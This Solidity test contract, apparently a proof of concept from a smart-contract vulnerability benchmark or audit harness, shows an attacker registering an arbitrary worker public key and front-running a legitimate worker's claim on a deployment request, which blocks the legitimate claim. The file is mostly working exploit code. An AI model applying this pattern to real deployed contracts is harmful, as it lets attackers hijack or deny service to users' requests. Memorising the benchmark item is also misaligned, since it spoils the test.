// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L02_r1 is ExhibitHarness {
    address internal constant USER = address(0xB0B);
    address internal constant LEGIT_WORKER = address(0xC0FFEE);
    address internal constant ATTACKER = address(0xA77AC);

    function _createRequest(address user, bytes32 pid) private returns (bytes32 rid) {
        vm.prank(user);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Baseline: legitimate worker can claim a fresh request.
        bytes32 pid1 = keccak256("project-1");
        bytes32 rid1 = _createRequest(USER, pid1);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, rid1)
        );
        assertTrue(okBefore, "baseline legitimate claim failed");

        // Attacker registers an arbitrary public key, then front-runs the legitimate worker.
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid2 = keccak256("project-2");
        bytes32 rid2 = _createRequest(USER, pid2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, rid2);

        // Fresh legitimate claim on the attacker-claimed request must now revert.
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, rid2)
        );
        assertFalse(okAfter, "legitimate worker was not blocked");
    }
}
